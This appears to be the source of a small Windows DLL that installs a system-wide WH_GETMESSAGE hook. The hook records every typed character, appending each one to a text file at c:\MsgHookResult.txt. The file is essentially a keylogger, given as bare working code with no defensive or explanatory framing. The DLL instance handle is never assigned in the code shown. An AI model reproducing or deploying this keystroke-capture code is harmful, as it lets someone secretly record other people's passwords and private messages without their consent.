#include <windows.h>
#include <stdio.h>
HINSTANCE ghInstDll = NULL;
HHOOK gMsgHook = NULL;
extern "C" __declspec(dllexport) LRESULT CALLBACK GetMsgHookProc(int nCode, WPARAM wParam, LPARAM lParam)
{
  MSG *lpMsg = ((MSG*)lParam);
  if (lpMsg->message == WM_CHAR)
  {
    FILE *fp = fopen("c:\\MsgHookResult.txt", "a");
    fprintf(fp, "%c", lpMsg->wParam);
    fclose(fp);
  }
  return CallNextHookEx(gMsgHook, nCode, wParam, lParam);
}
extern "C" __declspec(dllexport) BOOL InstallHook()
{
  gMsgHook = SetWindowsHookEx(WH_GETMESSAGE, GetMsgHookProc, ghInstDll, 0);
  return gMsgHook != NULL;
}
